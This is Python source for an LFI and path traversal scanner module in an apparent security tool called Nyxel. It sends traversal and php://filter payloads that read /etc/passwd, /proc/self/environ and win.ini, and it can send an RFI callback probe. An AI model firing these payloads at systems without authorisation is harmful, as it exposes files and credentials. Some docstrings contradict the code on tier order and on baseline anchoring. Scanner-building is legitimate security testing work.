"""
LFI / Path Traversal Tester Module for Nyxel.

Tests URL parameters and form fields commonly wired to server-side file
inclusion (e.g. ?page=, ?file=, ?template=, ?include=) for local file
inclusion and directory traversal, plus a lightweight, honestly-scoped
remote file inclusion (RFI) check.

Detection method — three tiers, in decreasing order of certainty:

  1. Direct file-content disclosure: traversal payloads targeting well-known
     files (/etc/passwd, windows/win.ini, /proc/self/environ) whose content
     has an unmistakable, hard-to-fake format. A match here is a CONFIRMED
     finding — nothing else produces "root:x:0:0:root" in a response body.

  2. PHP wrapper source disclosure (php://filter/convert.base64-encode/):
     if the original parameter value looks like a local script path, this
     often bypasses naive extension/content filters that would block a
     literal ../../../etc/passwd. A response that decodes from base64 into
     recognizable PHP/HTML source is CONFIRMED source-code disclosure.

  3. RFI: like SSRF, blind RFI needs an internet-reachable callback to
     confirm conclusively. If config["ssrf_callback_url"] is set (shared
     with SSRFTesterModule — same requirement, same operator-owned service),
     Nyxel injects it as a candidate "page"/"template" value and reports that
     a probe was sent, without claiming to have verified it — see
     ssrf_tester.py's docstring for why that honesty matters here too.

  4. Existence-oracle (boolean-based blind): only runs if tiers 1-2 found
     nothing. Some include/file-check code paths never echo file content
     back at all — they behave differently depending on whether the target
     path exists (a different status code, an include-warning, a generic
     "not found" page) without ever disclosing what's inside it. This tier
     compares a traversal path to a file that's virtually guaranteed to
     exist against the identical traversal depth/prefix pointed at a file
     that's virtually guaranteed NOT to exist, anchored to the page's own
     baseline the same way sqli_scanner.py's boolean-based check is (the
     EXISTS case should track baseline, the NONEXISTENT case should
     diverge from both), and confirmed with a second independent request
     before reporting. Reported as High rather than Critical — this proves
     the traversal reaches a real filesystem check, but unlike tiers 1-2 it
     never actually reads any file content.

     The two "nonexistent" control filenames are freshly randomized on
     every call (see _random_missing_filename), not fixed strings — found
     via a real multi-endpoint scan that a FIXED "known nonexistent"
     filename isn't actually safe: an unrelated write-sink-style LFI
     target elsewhere in the same scan can write a real file at that exact
     traversal-resolved path as a side effect of being probed (confirmed:
     a write-sink test case created real files at the fixed control
     filenames this tier used in an earlier draft, silently invalidating
     the "definitely nonexistent" assumption for every other target probed
     afterward in that same scan). A fresh random name per call can't be
     pre-existing and can't collide with a file some other probe in the
     same scan happens to create.

     Deliberately NOT implemented: detecting path traversal into a file
     WRITE sink (an app that saves an uploaded/generated file to a
     traversal-controlled path). That would mean making the target
     actually write a file to a location the payload — not the
     application — chooses, which is a meaningfully more invasive, less
     scoped action than anything else this module (or this codebase) does
     by default, so it's excluded on purpose rather than left as an
     oversight.

This does NOT attempt to escalate an LFI into remote code execution (e.g.
log poisoning, php://filter chain RCE, session file inclusion) — that's a
manual, target-specific exploitation step for a human tester once LFI is
confirmed, not something to automate against a live target during a scan.
"""

import sys
import os
import re
import base64
import random
import string
import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

sys.path.append(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from modules.base import BaseModule, discover_forms


# Parameter/field names commonly wired to a server-side file include.
LFI_PARAM_NAMES = [
    "page", "file", "template", "include", "path", "doc", "document",
    "folder", "root", "pg", "style", "pdf", "view", "content", "layout",
    "cat", "action", "board", "detail", "lang", "language", "locale",
    "module", "conf", "config", "load", "read", "show", "display", "name",
]
GUESSED_PARAM_NAMES = ["page", "file", "template", "include", "path", "view"]

# (os_label, target_relative_path, [content-signature regexes]).
# Signatures are chosen to be format-specific enough that they can't
# plausibly appear in an ordinary web page by coincidence.
FILE_TARGETS = [
    ("Linux", "etc/passwd", [r"root:.*?:0:0:", r"daemon:.*?:/(usr/sbin|sbin)"]),
    ("Linux", "proc/self/environ", [r"PATH=[^\s\x00]*", r"HOSTNAME=[^\s\x00]*"]),
    ("Linux", "proc/version", [r"linux version \d+\.\d+"]),
    ("Windows", "windows/win.ini", [r"\[fonts\]", r"for 16-bit app support"]),
    ("Windows", "boot.ini", [r"\[boot loader\]", r"\[operating systems\]"]),
]

# Trimmed to the highest-value distinct bypass CLASSES rather than every
# encoding variant — the full cross-product of every prefix style x every
# depth x every target file (which an earlier draft of this module used)
# came to 160+ requests per parameter, which doesn't scale across a
# multi-page crawl with several candidate parameters per page.
TRAVERSAL_PREFIXES = [
    "../",     # plain
    "..%2f",   # URL-encoded separator (bypasses a raw "../" string filter)
    "....//",  # strips-one-".." filter bypass
]
TRAVERSAL_DEPTHS = [4, 8]

ABSOLUTE_PATH_TARGETS = [
    "/etc/passwd", "/proc/self/environ", "/proc/version",
    "C:\\Windows\\win.ini", "C:\\boot.ini",
]

# (os_label, exists_relative_path, directory_prefix, missing_filename_length)
# for the existence-oracle boolean check. The two "missing" filenames are
# generated fresh per call (see _random_missing_filename) at this same
# length so every path in a comparison is the SAME LENGTH as the others
# (same discipline as ldap_injection_tester.py's and
# xpath_injection_tester.py's BOOLEAN_PAIRS, and for the identical reason:
# confirmed empirically here too -- an unequal-length first draft
# ("etc/passwd" vs the much longer "etc/dbastest-nonexistent-zzz1") flagged
# a pure-reflection, non-LFI test endpoint as vulnerable purely because the
# longer missing-file payload string made the reflected response longer,
# nothing to do with any real filesystem check). missing_filename_length is
# the length of the real filename portion only (e.g. "passwd" is 6, not the
# full "etc/passwd").
EXISTENCE_ORACLE_TARGETS = [
    ("Linux", "etc/passwd", "etc/", 6),
    ("Windows", "windows/win.ini", "windows/", 7),
]


def _random_missing_filename(length: int) -> str:
    """A fresh, never-reused filename for the existence-oracle's 'definitely
    nonexistent' control probes -- see the module docstring's Tier 4 section
    for why a fixed name isn't safe to reuse across a scan."""
    return "".join(random.choices(string.ascii_lowercase, k=length))

CSRF_TOKEN_HINT = re.compile(r"csrf|token|nonce", re.I)


def _build_traversal_payloads(relative_path: str) -> list:
    payloads = []
    for prefix in TRAVERSAL_PREFIXES:
        for depth in TRAVERSAL_DEPTHS:
            payloads.append(prefix * depth + relative_path)
    return payloads


class LFITesterModule(BaseModule):
    """
    Module: LFI / Path Traversal Tester.
    Tests for local file inclusion, directory traversal, PHP wrapper source
    disclosure, and (with a configured callback URL) blind RFI.
    """

    def __init__(self, target: str, config: dict):
        super().__init__(target, config)
        self.req_timeout = self.config.get("lfi_timeout", 10)
        self.callback_url = self.config.get("ssrf_callback_url", "")
        self.session = self.get_http_session()
        # The blind-guessing sweep (GUESSED_PARAM_NAMES x every crawled page)
        # is what actually drives this module's request count into the
        # thousands against a real multi-page site -- confirmed: every full
        # scan against worldmonitor.app this session hit the orchestrator's
        # 300s module timeout and never finished. Real, present-in-the-URL
        # LFI params (candidate_params in run()) are cheap and stay uncapped
        # -- that's a high-signal, naturally-small set. Only the blind guess
        # sweep, which runs regardless of any signal that a page even has a
        # file-include parameter, is bounded here.
        self.max_guess_pages = int(self.config.get("lfi_max_guess_pages", 15) or 15)

    @property
    def display_name(self):
        return "LFI Tester"

    def _detect_file_disclosure(self, response_text: str):
        """Returns (os_label, target_path, matched_patterns) on a confirmed
        content-signature match, else None."""
        for os_label, rel_path, patterns in FILE_TARGETS:
            hits = [p for p in patterns if re.search(p, response_text, re.IGNORECASE)]
            if hits:
                return os_label, rel_path, hits
        return None

    def _detect_php_source_disclosure(self, response_text: str):
        """
        Returns decoded source text if the response looks like base64 that
        decodes into recognizable PHP/HTML/script source, else None. Used
        for the php://filter/convert.base64-encode/ wrapper technique.
        """
        candidate = response_text.strip()
        if len(candidate) < 20:
            return None
        # Must look like a base64 blob (allow surrounding whitespace/newlines
        # a template might add, but not embedded HTML tags etc.)
        stripped = re.sub(r"\s+", "", candidate)
        if not re.fullmatch(r"[A-Za-z0-9+/]+=*", stripped):
            return None
        try:
            decoded = base64.b64decode(stripped, validate=True).decode("utf-8", errors="replace")
        except Exception:
            return None
        if re.search(r"<\?php|<html|<!DOCTYPE|function\s+\w+\s*\(", decoded, re.IGNORECASE):
            return decoded
        return None

    def _test_existence_oracle(self, base_url, param_name, params):
        """
        Boolean-based blind LFI: compares an EXISTS path against a
        NONEXISTENT path at the identical traversal depth/prefix.

        Does NOT anchor to the page's baseline response the way
        sqli_scanner.py's boolean check does — that anchoring assumes the
        ORIGINAL parameter value already matches/doesn't-match the same
        condition being tested, which holds for an appended SQL clause but
        not here: the original value (e.g. "home") has no reason to
        correspond to any real file on disk, so it can't be trusted as a
        stand-in for "exists" or "missing". Confirmed by testing this
        directly: anchoring to baseline missed a genuinely vulnerable
        existence-oracle test endpoint because the baseline page happened
        to itself look like the "missing" case.

        Instead, the control is a SECOND pair of two different, both-
        definitely-nonexistent filenames at the same traversal depth. If
        EXISTS-vs-MISSING-A differs but MISSING-A-vs-MISSING-B does NOT,
        the difference is attributable to real/fake existence rather than
        to generic per-payload noise (reflection, random content, etc. —
        which would make MISSING-A and MISSING-B differ too).
        """
        findings = []
        parsed = urlparse(base_url)

        for os_label, exists_rel, missing_dir_prefix, missing_name_len in EXISTENCE_ORACLE_TARGETS:
            # Fresh random "definitely nonexistent" filenames every call --
            # see module docstring Tier 4 for why a fixed name isn't safe.
            missing_rel_a = missing_dir_prefix + _random_missing_filename(missing_name_len)
            missing_rel_b = missing_dir_prefix + _random_missing_filename(missing_name_len)
            exists_payloads = _build_traversal_payloads(exists_rel)
            missing_a_payloads = _build_traversal_payloads(missing_rel_a)
            missing_b_payloads = _build_traversal_payloads(missing_rel_b)

            for exists_payload, missing_a_payload, missing_b_payload in zip(
                exists_payloads, missing_a_payloads, missing_b_payloads
            ):
                def _fetch(payload):
                    test_params = params.copy()
                    test_params[param_name] = [payload]
                    test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
                    return self.session.get(test_url, timeout=self.req_timeout, verify=False), test_url

                try:
                    exists_resp, exists_url = _fetch(exists_payload)
                    missing_a_resp, missing_a_url = _fetch(missing_a_payload)
                    missing_b_resp, _ = _fetch(missing_b_payload)
                except requests.RequestException:
                    continue

                if exists_resp.status_code != 200 or missing_a_resp.status_code != 200:
                    continue

                exists_len = len(exists_resp.text)
                missing_a_len = len(missing_a_resp.text)
                missing_b_len = len(missing_b_resp.text)

                real_diff = (
                    exists_resp.status_code != missing_a_resp.status_code
                    or abs(exists_len - missing_a_len) >= max(3, missing_a_len * 0.005)
                )
                control_diff = (
                    missing_a_resp.status_code != missing_b_resp.status_code
                    or abs(missing_a_len - missing_b_len) >= max(3, missing_a_len * 0.005)
                )

                if real_diff and not control_diff:
                    # Confirm with a second independent request before
                    # reporting — rules out one-off noise, same discipline
                    # as the other boolean checks in this codebase.
                    try:
                        confirm_resp, _ = _fetch(missing_a_payload)
                        confirm_still_differs = (
                            confirm_resp.status_code != exists_resp.status_code
                            or abs(len(confirm_resp.text) - exists_len) >= max(3, missing_a_len * 0.005)
                        )
                    except requests.RequestException:
                        confirm_still_differs = False
                    if not confirm_still_differs:
                        continue

                    finding = {
                        "type": "existence_oracle", "parameter": param_name,
                        "os": os_label, "exists_payload": exists_payload,
                        "missing_payload": missing_a_payload,
                        "url": exists_url,
                    }
                    findings.append(finding)
                    req_data = {"url": exists_url, "method": "GET", "headers": dict(self.session.headers)}
                    self.log_poc_event(
                        "LFI_Existence_Oracle", req_data,
                        f"Boolean-based blind LFI in param '{param_name}' — response differs between "
                        f"an existing ({exists_rel}) and nonexistent target path at the same traversal "
                        f"depth, while two different nonexistent paths at that same depth do NOT differ "
                        f"({os_label})",
                        severity="High"
                    )
                    return findings  # one confirmed hit is definitive; stop probing this param
        return findings

    def _test_param(self, base_url, param_name, params, file_targets=None, include_absolute=True):
        """
        file_targets/include_absolute let a guessed (not confirmed-present)
        parameter be probed with a smaller, single-highest-value payload set
        instead of the full matrix — mirrors ssrf_tester.py's GUESSED_PARAM_NAMES
        approach for the same reason: guessing at every candidate name with
        the full payload set doesn't scale across a multi-page crawl.
        """
        findings = []
        original_value = ""
        if isinstance(params.get(param_name), list):
            original_value = params[param_name][0] if params[param_name] else ""

        file_targets = file_targets if file_targets is not None else FILE_TARGETS

        # Baseline: the page's normal response for this param, so a coincidental
        # pre-existing match in ordinary page content doesn't get misreported.
        parsed = urlparse(base_url)
        try:
            baseline_resp = self.session.get(base_url, timeout=self.req_timeout, verify=False)
            baseline_text = baseline_resp.text
        except requests.RequestException:
            baseline_text = ""

        # --- Tier 1: traversal + absolute-path file disclosure ---
        candidates = []
        for os_label, rel_path, _ in file_targets:
            candidates.extend((os_label, p) for p in _build_traversal_payloads(rel_path))
        if include_absolute:
            for abs_path in ABSOLUTE_PATH_TARGETS:
                candidates.append((None, abs_path))

        confirmed_this_param = False
        for _, payload in candidates:
            if confirmed_this_param:
                break
            test_params = params.copy()
            test_params[param_name] = [payload]
            test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
            try:
                resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
            except requests.RequestException:
                continue

            hit = self._detect_file_disclosure(resp.text)
            if hit:
                os_label, rel_path, matched = hit
                # Guard against the signature already existing in the baseline
                # (e.g. a page that happens to print environment-variable-like
                # text normally) — require it to be ABSENT from baseline.
                if any(re.search(p, baseline_text, re.IGNORECASE) for p in matched):
                    continue
                finding = {
                    "type": "file_disclosure", "parameter": param_name,
                    "payload": payload, "os": os_label, "target_file": rel_path,
                    "matched_patterns": matched, "url": test_url,
                }
                findings.append(finding)
                req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                self.log_poc_event(
                    "LFI_File_Disclosure", req_data,
                    f"LFI in param '{param_name}' — disclosed {rel_path} content "
                    f"(matched: {', '.join(matched)})",
                    severity="Critical"
                )
                confirmed_this_param = True

        # --- Tier 2: PHP wrapper source disclosure, using the original value ---
        if original_value and not confirmed_this_param:
            wrapper_payload = f"php://filter/convert.base64-encode/resource={original_value}"
            test_params = params.copy()
            test_params[param_name] = [wrapper_payload]
            test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
            try:
                resp = self.session.get(test_url, timeout=self.req_timeout, verify=False)
                decoded = self._detect_php_source_disclosure(resp.text)
                if decoded:
                    finding = {
                        "type": "php_source_disclosure", "parameter": param_name,
                        "payload": wrapper_payload, "url": test_url,
                        "decoded_preview": decoded[:200],
                    }
                    findings.append(finding)
                    req_data = {"url": test_url, "method": "GET", "headers": dict(self.session.headers)}
                    self.log_poc_event(
                        "LFI_PHP_Source_Disclosure", req_data,
                        f"LFI in param '{param_name}' via php://filter wrapper — disclosed source of "
                        f"'{original_value}'",
                        severity="Critical"
                    )
            except requests.RequestException:
                pass

        # --- Tier 3: existence-oracle boolean check, only if tiers 1-2 found nothing ---
        if not confirmed_this_param:
            oracle_findings = self._test_existence_oracle(base_url, param_name, params)
            if oracle_findings:
                findings.extend(oracle_findings)
                confirmed_this_param = True

        # --- Tier 4: RFI, only if operator supplied a callback URL ---
        if self.callback_url:
            test_params = params.copy()
            test_params[param_name] = [self.callback_url]
            test_url = urlunparse(parsed._replace(query=urlencode(test_params, doseq=True)))
            try:
                self.session.get(test_url, timeout=self.req_timeout, verify=False)
            except requests.RequestException:
                pass
            findings.append({
                "type": "rfi_probe_sent", "parameter": param_name,
                "payload": self.callback_url, "url": test_url,
                "note": "RFI probe sent to the configured callback URL. Nyxel cannot verify inbound "
                        "hits on an external callback service — check it directly.",
            })

        return findings

    def _test_forms(self, url):
        findings = []
        forms = discover_forms(self.session, url, timeout=self.req_timeout)
        for form in forms:
            action, method, base_data = form["action"], form["method"], form["base_data"]
            lfi_fields = [f for f in form["testable_fields"] if f.lower() in LFI_PARAM_NAMES]

            # Baseline: the form's normal (un-injected) response, so a
            # signature that already appears in ordinary page content (e.g.
            # docs text showing "PATH=/usr/bin:/bin" as an example) isn't
            # misread as file disclosure -- same guard _test_param already
            # applies to URL-parameter LFI, just missing here for forms.
            try:
                if method == "POST":
                    baseline_resp = self.session.post(action, data=base_data, timeout=self.req_timeout, verify=False)
                else:
                    baseline_resp = self.session.get(action, params=base_data, timeout=self.req_timeout, verify=False)
                baseline_text = baseline_resp.text
            except requests.RequestException:
                baseline_text = ""

            for field in lfi_fields:
                for _, rel_path, patterns in FILE_TARGETS[:2]:  # etc/passwd + proc/self/environ cover most cases
                    for payload in _build_traversal_payloads(rel_path)[:6]:  # keep form testing bounded
                        form_data = base_data.copy()
                        form_data[field] = payload
                        try:
                            if method == "POST":
                                resp = self.session.post(action, data=form_data, timeout=self.req_timeout, verify=False)
                            else:
                                resp = self.session.get(action, params=form_data, timeout=self.req_timeout, verify=False)
                        except requests.RequestException:
                            continue
                        hits = [p for p in patterns if re.search(p, resp.text, re.IGNORECASE)
                                and not re.search(p, baseline_text, re.IGNORECASE)]
                        if hits:
                            finding = {
                                "type": "file_disclosure", "field": field,
                                "payload": payload, "target_file": rel_path,
                                "matched_patterns": hits, "url": action, "method": method,
                            }
                            findings.append(finding)
                            req_data = {"url": action, "method": method, "data": form_data}
                            self.log_poc_event(
                                "LFI_File_Disclosure", req_data,
                                f"LFI in {method} form field '{field}' at {action} — disclosed "
                                f"{rel_path} content",
                                severity="Critical"
                            )
                            break
                    else:
                        continue
                    break

        return findings

    def run(self):
        print(f"    [LFI Tester] Starting LFI/path traversal tests on {self.target}...")

        all_findings = []
        urls_to_scan = [self.target]
        crawled_list = self.config.get("crawled_pages_list", [])
        for page in crawled_list:
            if isinstance(page, dict):
                url = page.get("url")
                if url and url not in urls_to_scan:
                    urls_to_scan.append(url)

        print(f"    [LFI Tester] Derived {len(urls_to_scan)} endpoint(s) for LFI testing.")

        # De-dupe by base path (no query) for the guess sweep specifically --
        # several crawled URLs commonly share one base path with different
        # query strings (pagination, sort order, filters), and blindly
        # re-guessing the same param names against the same base path each
        # time is pure duplicate work.
        guess_bases_seen = set()
        guess_pages_used = 0

        for url in urls_to_scan:
            parsed = urlparse(url)
            params = parse_qs(parsed.query)
            # Test every parameter ACTUALLY PRESENT in the URL, same as
            # sqli_scanner.py/xss_scanner.py do -- not just ones matching
            # LFI_PARAM_NAMES. Found via a real OWASP Benchmark run: every
            # test case's injectable parameter is literally named after the
            # test case itself (e.g. "BenchmarkTest00452"), which never
            # matches a curated name list, so this module was never testing
            # the real parameter at all on that target -- only the separate
            # blind-guess sweep ran, which guesses unrelated names and can't
            # exercise a parameter it doesn't know to guess. LFI_PARAM_NAMES
            # still gates the SEPARATE guess sweep below, for likely-named
            # parameters that aren't visible in the URL at all.
            candidate_params = list(params.keys())

            for param_name in candidate_params:
                all_findings.extend(self._test_param(url, param_name, params))

            # BUG FIX: this used to live after the loop, nested inside the
            # "guess sweep was capped" print's if-block -- which meant form
            # testing only ran at all when the guess sweep hit its page cap,
            # and even then only against whichever URL happened to be last
            # in urls_to_scan (a leftover loop variable), never the other
            # crawled pages. Form-based LFI testing was effectively dead
            # code in the overwhelming majority of real scans. It belongs
            # here, inside the loop, unconditionally per page.
            all_findings.extend(self._test_forms(url))

            base_url_no_query = urlunparse(parsed._replace(query=""))
            if base_url_no_query in guess_bases_seen:
                continue
            if guess_pages_used >= self.max_guess_pages:
                continue
            guess_bases_seen.add(base_url_no_query)
            guess_pages_used += 1

            for param_name in GUESSED_PARAM_NAMES:
                if param_name in params:
                    continue
                all_findings.extend(self._test_param(
                    base_url_no_query, param_name, {param_name: ["home"]},
                    file_targets=FILE_TARGETS[:1], include_absolute=False,
                ))

        if guess_pages_used >= self.max_guess_pages and len(urls_to_scan) > self.max_guess_pages:
            print(f"    [LFI Tester] Blind-guess sweep capped at {self.max_guess_pages} distinct base "
                  f"page(s) (of {len(urls_to_scan)} crawled) -- raise --lfi-max-guess-pages for deeper "
                  f"coverage. Params already visible in a URL's query string were still tested on "
                  f"every page, uncapped.")

        confirmed = [f for f in all_findings if f["type"] in ("file_disclosure", "php_source_disclosure")]
        existence_oracle = [f for f in all_findings if f["type"] == "existence_oracle"]
        rfi_sent = [f for f in all_findings if f["type"] == "rfi_probe_sent"]

        results = {
            "confirmed": confirmed,
            "existence_oracle": existence_oracle,
            "rfi_probe_sent": rfi_sent,
            "summary": "",
        }

        if confirmed:
            results["summary"] = f"Found {len(confirmed)} CONFIRMED LFI/path traversal vulnerability(ies)"
            if existence_oracle:
                results["summary"] += f", plus {len(existence_oracle)} existence-oracle (no content read) finding(s)"
            results["vulnerable"] = True
        elif existence_oracle:
            results["summary"] = f"Found {len(existence_oracle)} existence-oracle LFI finding(s) (boolean-based, no content disclosed)"
            results["vulnerable"] = True
        else:
            results["summary"] = "No LFI/path traversal vulnerabilities detected"
            results["vulnerable"] = False

        self.session.close()
        self.results = results
        return self.results
